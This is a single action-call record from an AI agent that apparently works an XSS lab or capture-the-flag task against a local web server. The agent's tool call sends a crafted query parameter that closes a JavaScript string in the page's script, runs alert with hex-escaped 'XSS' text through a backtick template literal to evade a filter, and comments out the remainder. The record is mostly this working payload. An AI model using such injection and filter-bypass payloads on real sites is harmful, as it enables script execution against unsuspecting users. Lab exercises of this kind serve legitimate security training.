# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用反引号模板字符串绕过裸反斜杠语法错误

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 响应体script内出现 var name = \"\\\";alert(`XSS`)//\"; 闭合串逃逸并执行模板字符串alert","directly_call_identifier":"backtick_template_literal_alert_xss_final","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"alert","method":"GET","query-params":{"@prompt_tool_input_format":"AITAG","AITAG_NAME":"TOOL_PARAM_query_params","CONTENT":"name=\\\";alert(`\\x58\\x53\\x53`)//"},"redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32778/page"},"human_readable_thought":"用反引号模板字符串绕过裸反斜杠语法错误","next_movements":[{"content":"构造含'XSS'绕过payload并在HTTP响应script上下文保留","id":"xss_bypass_payload_construct_http_verify","op":"doing"}]}
```

